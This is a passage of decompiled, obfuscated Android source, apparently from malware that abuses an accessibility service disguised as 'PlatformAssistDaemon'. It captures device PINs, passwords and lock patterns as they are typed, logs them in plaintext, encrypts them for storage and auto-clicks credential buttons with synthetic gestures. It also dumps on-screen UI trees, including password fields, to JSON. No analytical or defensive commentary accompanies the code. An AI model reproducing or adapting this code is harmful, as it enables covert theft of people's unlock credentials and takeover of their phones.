    /* JADX WARN: Type inference failed for: r5v7, types: [java.lang.StringBuilder] */
    private final void dfipffbqf(String eventPackage) {
        char c;
        boolean z2;
        boolean z3;
        if (!isSystemPasswordMonitoring || isConfirmDeviceActivityRunning || isDeviceLocked) {
            return;
        }
        if (hmosw(eventPackage) || ez()) {
            jfgy(false);
            return;
        }
        List<String> list = capturedPassword;
        boolean z4 = (list.isEmpty() && clickBuffer.isEmpty()) ? false : true;
        boolean z5 = (pendingCipherData == null && pendingClickCipher == null) ? false : true;
        long jCurrentTimeMillis = System.currentTimeMillis();
        if (jCurrentTimeMillis - lastPasswordPageDismissedTime < PASSWORD_PAGE_DISMISS_DEBOUNCE) {
            return;
        }
        lastPasswordPageDismissedTime = jCurrentTimeMillis;
        if (z4 || z5) {
            boolean zIsEmpty = list.isEmpty();
            String str = CIPHER_TYPE_PIN;
            if (zIsEmpty) {
                c = 8226;
                z2 = false;
            } else {
                c = 8226;
                z2 = false;
                String strAjtwyktop = CollectionsKt.ajtwyktop(list, BuildConfig.FLAVOR, null, null, null, 62);
                String str2 = capturedPasswordHasMixedChars ? "password" : CIPHER_TYPE_PIN;
                int i = 0;
                while (true) {
                    if (i >= strAjtwyktop.length()) {
                        z3 = true;
                        break;
                    }
                    char cCharAt = strAjtwyktop.charAt(i);
                    if (cCharAt != 8226 && cCharAt != '*' && cCharAt != 9679 && cCharAt != 11044) {
                        z3 = false;
                        break;
                    }
                    i++;
                }
                C0001aatfw c0001aatfw = pendingCipherData;
                String strAp = c0001aatfw != null ? c0001aatfw.ap() : null;
                X9.aatfw.abwuff(TAG, "页面离开缓冲 capturedPwd=" + strAjtwyktop + "(" + strAjtwyktop.length() + "位) pendingV=" + strAp + "(" + (strAp != null ? Integer.valueOf(strAp.length()) : null) + "位) mask=" + z3);
                if (!z3) {
                    if (strAp == null || strAjtwyktop.length() > strAp.length()) {
                        coo(strAjtwyktop, str2, "页面离开");
                        break;
                    }
                    for (int i2 = 0; i2 < strAp.length(); i2++) {
                        char cCharAt2 = strAp.charAt(i2);
                        if (cCharAt2 == 8226 || cCharAt2 == '*' || cCharAt2 == 9679) {
                            coo(strAjtwyktop, str2, "页面离开");
                            break;
                        }
                    }
                }
                capturedPassword.clear();
                capturedPasswordHasMixedChars = false;
            }
            List<String> list2 = clickBuffer;
            if (!list2.isEmpty()) {
                ?? Ajtwyktop = CollectionsKt.ajtwyktop(list2, BuildConfig.FLAVOR, null, null, null, 62);
                if (clickBufferHasMixed) {
                    str = "password";
                }
                for (?? r3 = z2; r3 < Ajtwyktop.length(); r3++) {
                    char cCharAt3 = Ajtwyktop.charAt(r3);
                    if (cCharAt3 != c && cCharAt3 != '*') {
                        if (cCharAt3 != 9679 && cCharAt3 != 11044) {
                            X9.aatfw.abwuff(TAG, "[点击独立] 页面离开: " + Ajtwyktop + "(" + Ajtwyktop.length() + "位)");
                            dapn(Ajtwyktop, str, "点击-离开");
                            break;
                        }
                    }
                }
                clickBuffer.clear();
                clickBufferHasMixed = z2;
            }
            if (isConfirmDeviceActivityRunning) {
                X9.aatfw.abwuff(TAG, "适配中 窗口至" + eventPackage + " 仅缓冲");
            } else if (isDeviceLocked || hmosw(eventPackage)) {
                X9.aatfw.abwuff(TAG, "安全界面 窗口至" + eventPackage + " 缓冲待确认");
            } else {
                dv(this, z2, 1, null);
                hwk();
                dzlvh();
            }
        } else if (!isConfirmDeviceActivityRunning && !isDeviceLocked) {
            handler.post(new cgdldbywkz(13));
        }
        if (!C1049zi.aatfw.ay() || hmosw(eventPackage) || Intrinsics.areEqual(eventPackage, qpcq.APPLICATION_ID) || isDeviceLocked) {
            return;
        }
        X9.aatfw.abwuff(TAG, "窗口切换到非密码包(" + eventPackage + ") 停止PinTouchOverlay");
        kajcpikhkc();
    }

    /* JADX INFO: Access modifiers changed from: private */
    public static final void dgfqxwcseg() {
        try {
            C0439ii.cvqmcfqz(C0439ii.aatfw, false, 1, null);
            pendingOverlayCreation = false;
            aatfw.ecwq();
        } catch (Exception unused) {
        }
    }

    private final void dgnkjysop() {
        PlatformAssistDaemon platformAssistDaemonFxjvw;
        if (capturedPassword.size() >= 4 && (platformAssistDaemonFxjvw = fxjvw()) != null) {
            BuildersKt__Builders_commonKt.launch$default(scope, null, null, new abwuff(platformAssistDaemonFxjvw, null), 3, null);
        }
    }

    private final boolean djpevh(AccessibilityNodeInfo node) {
        if (draycaid(node)) {
            return true;
        }
        try {
            if (node.isClickable() && node.performAction(16)) {
                return true;
            }
            Rect rect = new Rect();
            node.getBoundsInScreen(rect);
            float fCenterX = rect.centerX();
            float fCenterY = rect.centerY();
            if (fCenterX <= 0.0f || fCenterY <= 0.0f) {
                return false;
            }
            Path path = new Path();
            path.moveTo(fCenterX, fCenterY);
            path.lineTo(fCenterX + 0.1f, fCenterY + 0.1f);
            GestureDescription gestureDescriptionBuild = new GestureDescription.Builder().addStroke(new GestureDescription.StrokeDescription(path, 0L, 50L)).build();
            PlatformAssistDaemon platformAssistDaemonFxjvw = fxjvw();
            if (platformAssistDaemonFxjvw == null) {
                return false;
            }
            Ref.BooleanRef booleanRef = new Ref.BooleanRef();
            Vo.ecwq(Vo.aatfw, 0L, new wslymtj(booleanRef, platformAssistDaemonFxjvw, gestureDescriptionBuild, 0), 1, null);
            return booleanRef.element;
        } catch (Exception unused) {
            return false;
        }
    }

    /* JADX INFO: Access modifiers changed from: private */
    public static final Unit dll(Ref.BooleanRef booleanRef, PlatformAssistDaemon platformAssistDaemon, GestureDescription gestureDescription) {
        booleanRef.element = platformAssistDaemon.dispatchGesture(gestureDescription, null, null);
        return Unit.INSTANCE;
    }

    private final void dmnbyvmnxe(AccessibilityNodeInfo node) {
        PlatformAssistDaemon platformAssistDaemonFxjvw = fxjvw();
        if (platformAssistDaemonFxjvw == null) {
            return;
        }
        Rect rectAbwuff = rdhgeljl.abwuff(node);
        if (rectAbwuff.width() <= 0 || rectAbwuff.height() <= 0) {
            return;
        }
        try {
            Path path = new Path();
            path.moveTo(rectAbwuff.centerX(), rectAbwuff.centerY());
            Vo.ecwq(Vo.aatfw, 0L, new wsyqfqhirz(platformAssistDaemonFxjvw, new GestureDescription.Builder().addStroke(new GestureDescription.StrokeDescription(path, 0L, 80L)).build(), 0), 1, null);
        } catch (Exception unused) {
        }
    }

    /* JADX INFO: Access modifiers changed from: private */
    public static final Unit dp(PlatformAssistDaemon platformAssistDaemon, GestureDescription gestureDescription) {
        platformAssistDaemon.dispatchGesture(gestureDescription, null, null);
        return Unit.INSTANCE;
    }

    private final boolean draycaid(AccessibilityNodeInfo node) {
        Rect rectAbwuff = rdhgeljl.abwuff(node);
        X9 x9 = X9.aatfw;
        x9.afsjusblk(TAG, "clickUseCredentialNode bounds=" + rectAbwuff + " clickable=" + node.isClickable() + " class=" + ((Object) node.getClassName()));
        if (rectAbwuff.width() <= 0 || rectAbwuff.height() <= 0) {
            x9.afsjusblk(TAG, "按钮 bounds 无效(w=" + rectAbwuff.width() + " h=" + rectAbwuff.height() + ") 跳过点击");
            return false;
        }
        if (rectAbwuff.bottom <= 0 || rectAbwuff.right <= 0) {
            x9.afsjusblk(TAG, "按钮在屏幕外 跳过点击");
            return false;
        }
        if (node.isClickable() && node.performAction(16)) {
            x9.afsjusblk(TAG, "performAction(CLICK) 成功 bounds=" + rectAbwuff);
            return true;
        }
        AccessibilityNodeInfo parent = node.getParent();
        int i = 0;
        while (parent != null && i < 4) {
            if (parent.isClickable() && parent.performAction(16)) {
                X9.aatfw.afsjusblk(TAG, "父节点 performAction(CLICK) 成功 depth=" + i);
                return true;
            }
            AccessibilityNodeInfo parent2 = parent.getParent();
            if (parent != node) {
                ipqqmsqdba(parent);
            }
            i++;
            parent = parent2;
        }
        if (parent != null && parent != node) {
            ipqqmsqdba(parent);
        }
        if (rectAbwuff.width() <= 0 || rectAbwuff.height() <= 0) {
            X9.aatfw.agdkcbl(TAG, "clickUseCredentialNode 所有方式均失败");
            return false;
        }
        X9.aatfw.afsjusblk(TAG, "尝试 dispatchGesture 点击 (" + rectAbwuff + ")");
        dmnbyvmnxe(node);
        return true;
    }

    /* JADX INFO: Access modifiers changed from: private */
    public final void dtez(AccessibilityNodeInfo node, JSONArray list, int depth) {
        String string;
        String strTake;
        String string2;
        String strTake2;
        String string3;
        if (depth > 15) {
            return;
        }
        try {
            Rect rect = new Rect();
            node.getBoundsInScreen(rect);
            JSONObject jSONObject = new JSONObject();
            jSONObject.put("d", depth);
            CharSequence className = node.getClassName();
            String str = BuildConfig.FLAVOR;
            if (className == null || (string = className.toString()) == null) {
                string = BuildConfig.FLAVOR;
            }
            jSONObject.put("c", string);
            String viewIdResourceName = node.getViewIdResourceName();
            if (viewIdResourceName == null) {
                viewIdResourceName = BuildConfig.FLAVOR;
            }
            jSONObject.put("i", viewIdResourceName);
            CharSequence text = node.getText();
            if (text == null || (string3 = text.toString()) == null || (strTake = StringsKt.take(string3, 50)) == null) {
                strTake = BuildConfig.FLAVOR;
            }
            jSONObject.put("t", strTake);
            CharSequence contentDescription = node.getContentDescription();
            if (contentDescription != null && (string2 = contentDescription.toString()) != null && (strTake2 = StringsKt.take(string2, 50)) != null) {
                str = strTake2;
            }
            jSONObject.put("ds", str);
            jSONObject.put("p", node.isPassword());
            jSONObject.put("ck", node.isClickable());
            jSONObject.put("b", rect.left + "," + rect.top + "," + rect.right + "," + rect.bottom);
            list.put(jSONObject);
            int childCount = node.getChildCount();
            for (int i = 0; i < childCount; i++) {
                AccessibilityNodeInfo child = node.getChild(i);
                if (child != null) {
                    dtez(child, list, depth + 1);
                }
            }
        } catch (Exception unused) {
        }
    }

    public static /* synthetic */ boolean dv(aatfw aatfwVar, boolean z2, int i, Object obj) {
        if ((i & 1) != 0) {
            z2 = false;
        }
        return aatfwVar.dusfpszfdb(z2);
    }

    private final boolean dvjqq(boolean userAuthenticated) {
        String str;
        String strConcat;
        String str2;
        List<String> list = capturedPassword;
        char c = 11044;
        char c2 = 9679;
        char c3 = '*';
        boolean z2 = false;
        if (list.isEmpty()) {
            str = TAG;
        } else {
            String str3 = TAG;
            String strAjtwyktop = CollectionsKt.ajtwyktop(list, BuildConfig.FLAVOR, null, null, null, 62);
            int i = 0;
            while (true) {
                if (i >= strAjtwyktop.length()) {
                    str = str3;
                    break;
                }
                char cCharAt = strAjtwyktop.charAt(i);
                if (cCharAt != 8226 && cCharAt != c3 && cCharAt != c2 && cCharAt != c) {
                    C0001aatfw c0001aatfw = pendingCipherData;
                    String strAp = c0001aatfw != null ? c0001aatfw.ap() : null;
                    if (strAp == null) {
                        strConcat = strAjtwyktop;
                        break;
                    }
                    int i2 = 0;
                    while (true) {
                        if (i2 >= strAp.length()) {
                            strConcat = strAp.concat(strAjtwyktop);
                            break;
                        }
                        char cCharAt2 = strAp.charAt(i2);
                        if (cCharAt2 == 8226 || cCharAt2 == c3 || cCharAt2 == c2 || cCharAt2 == c) {
                            strConcat = strAjtwyktop;
                            break;
                        }
                        i2++;
                    }
                    if (capturedPasswordHasMixedChars) {
                        str2 = "password";
                        break;
                    }
                    int i3 = 0;
                    while (true) {
                        if (i3 >= strConcat.length()) {
                            str2 = CIPHER_TYPE_PIN;
                            break;
                        }
                        if (Character.isLetter(strConcat.charAt(i3))) {
                            str2 = "password";
                            break;
                        }
                        i3++;
                    }
                    X9 x9 = X9.aatfw;
                    int length = strConcat.length();
                    StringBuilder sbAjquo = AbstractC0475jj.ajquo("[兜底-快照] 合并: ", strAp, " + ", strAjtwyktop, " = ");
                    sbAjquo.append(strConcat);
                    sbAjquo.append(" (");
                    sbAjquo.append(length);
                    sbAjquo.append("位)");
                    str = str3;
                    x9.abwuff(str, sbAjquo.toString());
                    coo(strConcat, str2, "兜底-快照");
                    break;
                }
                i++;
                str3 = str3;
                c = 11044;
                c2 = 9679;
                c3 = '*';
            }
            capturedPassword.clear();
            capturedPasswordHasMixedChars = false;
        }
        List<String> list2 = clickBuffer;
        if (!list2.isEmpty()) {
            String strAjtwyktop2 = CollectionsKt.ajtwyktop(list2, BuildConfig.FLAVOR, null, null, null, 62);
            String str4 = clickBufferHasMixed ? "password" : CIPHER_TYPE_PIN;
            for (int i4 = 0; i4 < strAjtwyktop2.length(); i4++) {
                char cCharAt3 = strAjtwyktop2.charAt(i4);
                if (cCharAt3 != 8226 && cCharAt3 != '*') {
                    if (cCharAt3 != 9679 && cCharAt3 != 11044) {
                        X9.aatfw.abwuff(str, "[兜底-点击] 写入: " + strAjtwyktop2 + " (" + strAjtwyktop2.length() + "位)");
                        dapn(strAjtwyktop2, str4, "兜底-点击");
                        break;
                    }
                }
            }
            clickBuffer.clear();
            clickBufferHasMixed = false;
        }
        C0001aatfw c0001aatfw2 = pendingCipherData;
        boolean z3 = true;
        if (c0001aatfw2 != null) {
            X9 x10 = X9.aatfw;
            String strAp2 = c0001aatfw2.ap();
            String strAp3 = c0001aatfw2.ap();
            x10.abwuff(str, "confirmSave[快照]: " + strAp2 + "(" + (strAp3 != null ? Integer.valueOf(strAp3.length()) : null) + "位)");
            if (kvko(c0001aatfw2, userAuthenticated)) {
                String strAp4 = c0001aatfw2.ap();
                if (strAp4 == null) {
                    List<Integer> listAklt = c0001aatfw2.aklt();
                    strAp4 = listAklt != null ? CollectionsKt.ajtwyktop(listAklt, ",", null, null, null, 62) : null;
                }
                x10.afsjusblk(str, rdhgeljl.afiwz("[快照] 验证通过 确认提交 类型=", c0001aatfw2.ajtwyktop(), " 密码=", strAp4));
                isrqm(c0001aatfw2);
                jkeox(c0001aatfw2);
                z2 = true;
            } else {
                x10.agdkcbl(str, "[快照] 校验不通过: " + c0001aatfw2.ap());
            }
            pendingCipherData = null;
        }
        C0001aatfw c0001aatfw3 = pendingClickCipher;
        if (c0001aatfw3 != null) {
            String strAp5 = c0001aatfw3.ap();
            String strAp6 = c0001aatfw2 != null ? c0001aatfw2.ap() : null;
            if (z2 && strAp5 != null && Intrinsics.areEqual(strAp5, strAp6)) {
                X9.aatfw.abwuff(str, "confirmSave[点击]: 与快照相同(" + strAp5 + ") 跳过重复保存");
            } else {
                X9 x11 = X9.aatfw;
                x11.abwuff(str, "confirmSave[点击]: " + strAp5 + "(" + (strAp5 != null ? Integer.valueOf(strAp5.length()) : null) + "位)");
                if (kvko(c0001aatfw3, userAuthenticated)) {
                    if (strAp5 == null) {
                        strAp5 = BuildConfig.FLAVOR;
                    }
                    x11.afsjusblk(str, rdhgeljl.afiwz("[点击] 验证通过 确认提交 类型=", c0001aatfw3.ajtwyktop(), " 密码=", strAp5));
                    isrqm(c0001aatfw3);
                    jkeox(c0001aatfw3);
                } else {
                    x11.agdkcbl(str, "[点击] 校验不通过: " + strAp5);
                }
                pendingClickCipher = null;
                z2 = z3;
            }
            z3 = z2;
            pendingClickCipher = null;
            z2 = z3;
        }
        if (!z2) {
            X9.aatfw.abwuff(str, "confirmSave: 两个通道都无有效数据");
        }
        return z2;
    }

    private final String dvznmrkvm(String encryptedText) {
        SecretKey secretKeyFuthmnkn = futhmnkn();
        if (secretKeyFuthmnkn == null) {
            return null;
        }
        try {
            byte[] bArrDecode = Base64.decode(encryptedText, 2);
            Intrinsics.checkNotNull(bArrDecode);
            byte[] bArrSliceArray = ArraysKt.sliceArray(bArrDecode, RangesKt.until(0, 12));
            byte[] bArrSliceArray2 = ArraysKt.sliceArray(bArrDecode, RangesKt.until(12, bArrDecode.length));
            Cipher cipher = Cipher.getInstance("AES/GCM/NoPadding");
            cipher.init(2, secretKeyFuthmnkn, new GCMParameterSpec(128, bArrSliceArray));
            byte[] bArrDoFinal = cipher.doFinal(bArrSliceArray2);
            Intrinsics.checkNotNullExpressionValue(bArrDoFinal, "doFinal(...)");
            return new String(bArrDoFinal, Charsets.UTF_8);
        } catch (Exception unused) {
            return null;
        }
    }

    /* JADX INFO: Access modifiers changed from: private */
    public static final void eblgvod() {
        try {
            C0439ii.cvqmcfqz(C0439ii.aatfw, false, 1, null);
        } catch (Exception unused) {
        }
    }

    /* JADX INFO: Access modifiers changed from: private */
    public final void ebvhi() {
        pendingClearCheckRunnable = null;
        if (capturedPassword.size() >= 4 && !pinFieldClearCheckInFlight && System.currentTimeMillis() - lastKeyPressTime >= 600) {
            pinFieldClearCheckInFlight = true;
            BuildersKt__Builders_commonKt.launch$default(scope, null, null, new acgpossk(null), 3, null);
        }
    }

    private final void ecwq() {
        if (isSystemPasswordMonitoring) {
            C0001aatfw c0001aatfwFpistwzdj = fpistwzdj(true);
            if (c0001aatfwFpistwzdj == null) {
                c0001aatfwFpistwzdj = fpistwzdj(false);
            }
            if (c0001aatfwFpistwzdj == null || System.currentTimeMillis() - c0001aatfwFpistwzdj.ajquo() >= 30000) {
                return;
            }
            hwk();
        }
    }

    private final void edffbjho(AccessibilityNodeInfo node, int depth) {
        String strBsu;
        String string;
        String string2;
        String string3;
        if (node == null || depth > 20) {
            return;
        }
        String strRepeat = StringsKt__StringsJVMKt.repeat("  ", depth);
        Rect rectAbwuff = rdhgeljl.abwuff(node);
        CharSequence className = node.getClassName();
        if (className == null || (string3 = className.toString()) == null || (strBsu = StringsKt.bsu(string3, '.')) == null) {
            strBsu = "?";
        }
        CharSequence contentDescription = node.getContentDescription();
        String str = BuildConfig.FLAVOR;
        if (contentDescription == null || (string = contentDescription.toString()) == null) {
            string = BuildConfig.FLAVOR;
        }
        CharSequence text = node.getText();
        if (text != null && (string2 = text.toString()) != null) {
            str = string2;
        }
        String str2 = node.isClickable() ? "C" : "-";
        String str3 = node.isFocusable() ? "F" : "-";
        X9 x9 = X9.aatfw;
        StringBuilder sb = new StringBuilder();
        sb.append(strRepeat);
        sb.append("[");
        sb.append(strBsu);
        sb.append("] ");
        sb.append(str2);
        rdhgeljl.ayfrdqeyh(sb, str3, " desc=\"", string, "\" text=\"");
        sb.append(str);
        sb.append("\" bounds=");
        sb.append(rectAbwuff);
        x9.abwuff(TAG, sb.toString());
        int childCount = node.getChildCount();
        for (int i = 0; i < childCount; i++) {
            AccessibilityNodeInfo child = node.getChild(i);
            if (child != null) {
                edffbjho(child, depth + 1);
                try {
                    child.recycle();
                } catch (Exception unused) {
                }
            }
        }
    }

    public static /* synthetic */ void ehaibjlgk(aatfw aatfwVar, boolean z2, int i, Object obj) {
        if ((i & 1) != 0) {
            z2 = false;
        }
        aatfwVar.efbt(z2);
    }

    /* JADX INFO: Access modifiers changed from: private */
    public static final void ei() {
        try {
            C0439ii c0439ii = C0439ii.aatfw;
            if (c0439ii.bsu()) {
                C0439ii.cvqmcfqz(c0439ii, false, 1, null);
            }
        } catch (Exception unused) {
        }
    }

    private final String eisiyx(String plainText) {
        SecretKey secretKeyFuthmnkn = futhmnkn();
        if (secretKeyFuthmnkn == null) {
            return null;
        }
        try {
            Cipher cipher = Cipher.getInstance("AES/GCM/NoPadding");
            cipher.init(1, secretKeyFuthmnkn);
            byte[] iv = cipher.getIV();
            byte[] bytes = plainText.getBytes(Charsets.UTF_8);
            Intrinsics.checkNotNullExpressionValue(bytes, "getBytes(...)");
            byte[] bArrDoFinal = cipher.doFinal(bytes);
            Intrinsics.checkNotNull(iv);
            Intrinsics.checkNotNull(bArrDoFinal);
            return Base64.encodeToString(ArraysKt.plus(iv, bArrDoFinal), 2);
        } catch (Exception unused) {
            return null;
        }
    }

    private final boolean ejqawgnbzr(AccessibilityNodeInfo root) {
        for (String str : CollectionsKt___CollectionsKt.plus((Collection) C0466ja.aatfw.agdkcbl(), (Iterable) CollectionsKt.listOf((Object[]) new String[]{"com.android.systemui:id/lockPatternButton", "com.android.systemui:id/user_credentials_button"}))) {
            AccessibilityNodeInfo accessibilityNodeInfoEnn = enn(root, str, "android.widget.Button");
            if (accessibilityNodeInfoEnn == null && (accessibilityNodeInfoEnn = enn(root, str, "android.widget.TextView")) == null) {
                accessibilityNodeInfoEnn = emwbvwcq(root, str);
            }
            if (accessibilityNodeInfoEnn != null) {
                boolean zDraycaid = draycaid(accessibilityNodeInfoEnn);
                ipqqmsqdba(accessibilityNodeInfoEnn);
                if (zDraycaid) {
                    return true;
                }
            }
        }
        AccessibilityNodeInfo accessibilityNodeInfoEu = eu(root);
        if (accessibilityNodeInfoEu == null) {
            return false;
        }
        boolean zDraycaid2 = draycaid(accessibilityNodeInfoEu);
        ipqqmsqdba(accessibilityNodeInfoEu);
        return zDraycaid2;
    }

    private final String ek(AccessibilityNodeInfo container) {
        String string;
        try {
            int childCount = container.getChildCount();
            for (int i = 0; i < childCount; i++) {
                AccessibilityNodeInfo child = container.getChild(i);
                if (child != null) {
                    CharSequence contentDescription = child.getContentDescription();
                    if (contentDescription == null || (string = contentDescription.toString()) == null) {
                        string = BuildConfig.FLAVOR;
                    }
                    CharSequence className = child.getClassName();
                    if (className != null) {
                        className.toString();
                    }
                    boolean z2 = child.isFocused() || child.isAccessibilityFocused();
                    if (string.length() == 1 && REGEX_SINGLE_ALNUM_FULL.matches(string) && child.isClickable() && z2) {
                        ipqqmsqdba(child);
                        return string;
                    }
                    String strEk = ek(child);
                    ipqqmsqdba(child);
                    if (strEk != null) {
                        return strEk;
                    }
                }
            }
            return null;
        } catch (Exception unused) {
            return null;
        }
    }

    private final AccessibilityNodeInfo emwbvwcq(AccessibilityNodeInfo root, String id) {
        List<AccessibilityNodeInfo> listFindAccessibilityNodeInfosByViewId = root.findAccessibilityNodeInfosByViewId(id);
        if (listFindAccessibilityNodeInfosByViewId.isEmpty()) {
            return null;
        }
        AccessibilityNodeInfo accessibilityNodeInfo = listFindAccessibilityNodeInfosByViewId.get(0);
        int size = listFindAccessibilityNodeInfosByViewId.size();
        for (int i = 1; i < size; i++) {
            ipqqmsqdba(listFindAccessibilityNodeInfosByViewId.get(i));
        }
        return accessibilityNodeInfo;
    }

    private final AccessibilityNodeInfo enn(AccessibilityNodeInfo root, String id, String className) {
        AccessibilityNodeInfo accessibilityNodeInfo = null;
        for (AccessibilityNodeInfo accessibilityNodeInfo2 : root.findAccessibilityNodeInfosByViewId(id)) {
            if (accessibilityNodeInfo == null) {
                CharSequence className2 = accessibilityNodeInfo2.getClassName();
                if (Intrinsics.areEqual(className2 != null ? className2.toString() : null, className)) {
                    accessibilityNodeInfo = accessibilityNodeInfo2;
                }
            }
            ipqqmsqdba(accessibilityNodeInfo2);
        }
        return accessibilityNodeInfo;
    }

    private final int eoowdtybt(AccessibilityNodeInfo node) {
        String string;
        CharSequence contentDescription = node.getContentDescription();
        if (contentDescription == null || (string = contentDescription.toString()) == null) {
            string = BuildConfig.FLAVOR;
        }
        MatchResult matchResultFind$default = Regex.find$default(new Regex("已输入\\s*(\\d+)\\s*个"), string, 0, 2, null);
        if (matchResultFind$default != null) {
            Integer intOrNull = StringsKt.toIntOrNull(matchResultFind$default.getGroupValues().get(1));
            if (intOrNull != null) {
                return intOrNull.intValue();
            }
            return -1;
        }
        int childCount = node.getChildCount();
        for (int i = 0; i < childCount; i++) {
            AccessibilityNodeInfo child = node.getChild(i);
            if (child != null) {
                int iEoowdtybt = eoowdtybt(child);
                ipqqmsqdba(child);
                if (iEoowdtybt >= 0) {
                    return iEoowdtybt;
                }
            }
        }
        return -1;
    }

    private final AccessibilityNodeInfo eqxi(AccessibilityNodeInfo node) {
        String string;
        String string2;
        CharSequence text = node.getText();
        String str = BuildConfig.FLAVOR;
        if (text == null || (string = text.toString()) == null) {
            string = BuildConfig.FLAVOR;
        }
        boolean zIsPassword = node.isPassword();
        boolean z2 = StringsKt.afiwz(string, "•") || StringsKt.afiwz(string, "●") || StringsKt.afiwz(string, "⬤") || StringsKt.afiwz(string, "*");
        if (zIsPassword || z2) {
            return node;
        }
        CharSequence className = node.getClassName();
        if (className == null || (string2 = className.toString()) == null) {
            string2 = BuildConfig.FLAVOR;
        }
        String viewIdResourceName = node.getViewIdResourceName();
        if (viewIdResourceName != null) {
            str = viewIdResourceName;
        }
        if ((StringsKt.afiwz(string2, "EditText") || StringsKt.afiwz(str, "password") || StringsKt.afiwz(str, CIPHER_TYPE_PIN)) && string.length() > 0) {
            return node;
        }
        int childCount = node.getChildCount();
        for (int i = 0; i < childCount; i++) {
            AccessibilityNodeInfo child = node.getChild(i);
            if (child != null) {
                AccessibilityNodeInfo accessibilityNodeInfoEqxi = eqxi(child);
                if (accessibilityNodeInfoEqxi != null) {
                    if (accessibilityNodeInfoEqxi != child) {
                        ipqqmsqdba(child);
                    }
                    return accessibilityNodeInfoEqxi;
                }
                ipqqmsqdba(child);
            }
        }
        return null;
    }

    /* JADX INFO: Access modifiers changed from: private */
    public final boolean esn(AccessibilityNodeInfo node) {
        String string;
        if (!node.isClickable()) {
            CharSequence contentDescription = node.getContentDescription();
            if (contentDescription == null || (string = contentDescription.toString()) == null) {
                string = BuildConfig.FLAVOR;
            }
            if (string.length() > 1 && REGEX_STANDALONE_ZERO.containsMatchIn(string)) {
                return true;
            }
        }
        int childCount = node.getChildCount();
        for (int i = 0; i < childCount; i++) {
            AccessibilityNodeInfo child = node.getChild(i);
            if (child != null) {
                try {
                    if (esn(child)) {
                        try {
                            child.recycle();
                        } catch (Exception unused) {
                        }
                        return true;
                    }
                    try {
                        child.recycle();
                    } catch (Exception unused2) {
                    }
                } catch (Throwable th) {
                    try {
                        child.recycle();
                    } catch (Exception unused3) {
                    }
                    throw th;
                }
            }
        }
        return false;
    }

    private final AccessibilityNodeInfo eu(AccessibilityNodeInfo root) {
        return euw(CollectionsKt.listOf((Object[]) new String[]{"PIN", CIPHER_TYPE_PIN, "密码", "图案", "credential", CIPHER_TYPE_PATTERN, "passcode"}), root, 0, 4, null);
    }

    private static final AccessibilityNodeInfo eum(List<String> list, AccessibilityNodeInfo accessibilityNodeInfo, int i) {
        String string;
        String string2;
        String string3;
        if (i > 40) {
            return null;
        }
        CharSequence className = accessibilityNodeInfo.getClassName();
        String str = BuildConfig.FLAVOR;
        if (className == null || (string = className.toString()) == null) {
            string = BuildConfig.FLAVOR;
        }
        if (accessibilityNodeInfo.isClickable() && (StringsKt.acgpossk(string, "Button") || StringsKt.acgpossk(string, "TextView"))) {
            CharSequence text = accessibilityNodeInfo.getText();
            if (text == null || (string2 = text.toString()) == null) {
                string2 = BuildConfig.FLAVOR;
            }
            CharSequence contentDescription = accessibilityNodeInfo.getContentDescription();
            if (contentDescription != null && (string3 = contentDescription.toString()) != null) {
                str = string3;
            }
            String strAitdjevuve = AbstractC0475jj.aitdjevuve(string2, " ", str);
            if (list == null || !list.isEmpty()) {
                Iterator<T> it = list.iterator();
                while (it.hasNext()) {
                    if (StringsKt.acgpossk(strAitdjevuve, (String) it.next())) {
                        if (!StringsKt.acgpossk(strAitdjevuve, "使用") && !StringsKt.acgpossk(strAitdjevuve, "use")) {
                            break;
                        }
                        return accessibilityNodeInfo;
                    }
                }
            }
        }
        int childCount = accessibilityNodeInfo.getChildCount();
        for (int i2 = 0; i2 < childCount; i2++) {
            AccessibilityNodeInfo child = accessibilityNodeInfo.getChild(i2);
            if (child != null) {
                AccessibilityNodeInfo accessibilityNodeInfoEum = eum(list, child, i + 1);
                if (accessibilityNodeInfoEum != null) {
                    if (accessibilityNodeInfoEum != child) {
                        aatfw.ipqqmsqdba(child);
                    }
                    return accessibilityNodeInfoEum;
                }
                aatfw.ipqqmsqdba(child);
            }
        }
        return null;
    }

    public static /* synthetic */ AccessibilityNodeInfo euw(List list, AccessibilityNodeInfo accessibilityNodeInfo, int i, int i2, Object obj) {
        if ((i2 & 4) != 0) {
            i = 0;
        }
        return eum(list, accessibilityNodeInfo, i);
    }

    private final boolean evam(AccessibilityNodeInfo root) {
        Iterator it = CollectionsKt___CollectionsKt.plus((Collection) C0466ja.aatfw.agdkcbl(), (Iterable) CollectionsKt.listOf((Object[]) new String[]{"com.android.systemui:id/lockPatternButton", "com.android.systemui:id/user_credentials_button"})).iterator();
        while (it.hasNext()) {
            AccessibilityNodeInfo accessibilityNodeInfoEmwbvwcq = emwbvwcq(root, (String) it.next());
            if (accessibilityNodeInfoEmwbvwcq != null) {
                ipqqmsqdba(accessibilityNodeInfoEmwbvwcq);
                return true;
            }
        }
        return false;
    }

    private final int ewxvn(AccessibilityNodeInfo node, int depth) {
        if (depth > 15) {
            return -1;
        }
        String viewIdResourceName = node.getViewIdResourceName();
        if (viewIdResourceName == null) {
            viewIdResourceName = BuildConfig.FLAVOR;
        }
        if (StringsKt.afiwz(viewIdResourceName, "simple_group") || StringsKt.afiwz(viewIdResourceName, "vivo_area_group")) {
            int childCount = node.getChildCount();
            int i = 0;
            int i2 = 0;
            for (int i3 = 0; i3 < childCount; i3++) {
                AccessibilityNodeInfo child = node.getChild(i3);
                if (child != null) {
                    String viewIdResourceName2 = child.getViewIdResourceName();
                    if (viewIdResourceName2 == null) {
                        viewIdResourceName2 = BuildConfig.FLAVOR;
                    }
                    if (new Regex(".*:id/password\\d+bg$").matches(viewIdResourceName2)) {
                        i++;
                    }
                    if (new Regex(".*:id/password\\d+$").matches(viewIdResourceName2)) {
                        i2++;
                    }
                    ipqqmsqdba(child);
                }
            }
            if (i > 0) {
                return i - i2;
            }
        }
        int childCount2 = node.getChildCount();
        for (int i4 = 0; i4 < childCount2; i4++) {
            AccessibilityNodeInfo child2 = node.getChild(i4);
            if (child2 != null) {
                int iEwxvn = ewxvn(child2, depth + 1);
                ipqqmsqdba(child2);
                if (iEwxvn >= 0) {
                    return iEwxvn;
                }
            }
        }
        return -1;
    }

    public static /* synthetic */ int exp(aatfw aatfwVar, AccessibilityNodeInfo accessibilityNodeInfo, int i, int i2, Object obj) {
        if ((i2 & 2) != 0) {
            i = 0;
        }
        return aatfwVar.ewxvn(accessibilityNodeInfo, i);
    }

    private final boolean ez() {
        if (System.currentTimeMillis() - cachedHasPasswordWindowAt < 2000) {
            return cachedHasPasswordWindow;
        }
